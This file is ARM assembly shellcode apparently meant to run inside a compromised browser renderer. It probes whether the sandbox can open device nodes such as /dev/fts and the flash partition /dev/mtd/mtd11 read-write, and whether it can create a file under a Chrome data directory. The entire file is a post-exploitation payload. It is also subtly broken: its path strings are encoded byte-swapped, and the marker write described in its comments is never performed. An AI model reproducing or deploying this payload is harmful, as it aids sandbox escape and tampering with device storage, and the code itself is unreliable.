.arm
.syntax unified
.global _start
@ o1: FILE-ACCESS SAMPLER from renderer native code (returning readout).
@   open("/dev/fts", O_RDWR)        -> +0x18
@   open("/proc/fts", O_RDONLY)     -> +0x1c
@   open("/data/chrome/tmp/chk", O_RDWR|O_CREAT, 0666) -> +0x20
@   open("/dev/mtd/mtd11", O_RDWR)  -> +0x24
@   If any fd >= 0, write a marker via that fd -> +0x28
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #0
1:  str r3, [r11, r2]
    add r2, r2, #4
    cmp r2, #0x200
    bne 1b
    @ strings at 0x200+
    @ "/dev/fts\0" at 0x200
    movw r3, #0x2f64
    movt r3, #0x7665
    str r3, [r11, #0x200]
    movw r3, #0x7466
    movt r3, #0x0073
    str r3, [r11, #0x204]
    @ "/proc/fts\0" at 0x210
    movw r3, #0x2f70
    movt r3, #0x6f72
    str r3, [r11, #0x210]
    movw r3, #0x2f63
    movt r3, #0x7466
    str r3, [r11, #0x214]
    movw r3, #0x0073
    str r3, [r11, #0x218]
    @ "/data/chrome/tmp/chk\0" at 0x220
    movw r3, #0x2f64
    movt r3, #0x7461
    str r3, [r11, #0x220]
    movw r3, #0x2f61
    movt r3, #0x6863
    str r3, [r11, #0x224]
    movw r3, #0x6f72
    movt r3, #0x656d
    str r3, [r11, #0x228]
    movw r3, #0x742f
    movt r3, #0x706d
    str r3, [r11, #0x22c]
    movw r3, #0x632f
    movt r3, #0x6b68
    str r3, [r11, #0x230]
    mov r3, #0
    str r3, [r11, #0x234]
    @ "/dev/mtd/mtd11\0" at 0x240
    movw r3, #0x2f64
    movt r3, #0x7665
    str r3, [r11, #0x240]
    movw r3, #0x6d2f
    movt r3, #0x6474
    str r3, [r11, #0x244]
    movw r3, #0x6d2f
    movt r3, #0x6474
    str r3, [r11, #0x248]
    movw r3, #0x3131
    str r3, [r11, #0x24c]
    mov r3, #0
    str r3, [r11, #0x250]
    @ open("/dev/fts", O_RDWR)
    add r0, r11, #0x200
    mov r1, #2
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x18]
    @ open("/proc/fts", O_RDONLY)
    add r0, r11, #0x210
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x1c]
    @ open("/data/chrome/tmp/chk", O_RDWR|O_CREAT, 0666)
    add r0, r11, #0x220
    movw r1, #0x0242
    mov r2, #0x1b6
    mov r7, #5
    svc #0
    str r0, [r11, #0x20]
    @ open("/dev/mtd/mtd11", O_RDWR)
    add r0, r11, #0x240
    mov r1, #2
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x24]
    mov r3, #0x77
    str r3, [r11, #0x28]
    mov r0, r11
    pop {r4-r11, pc}
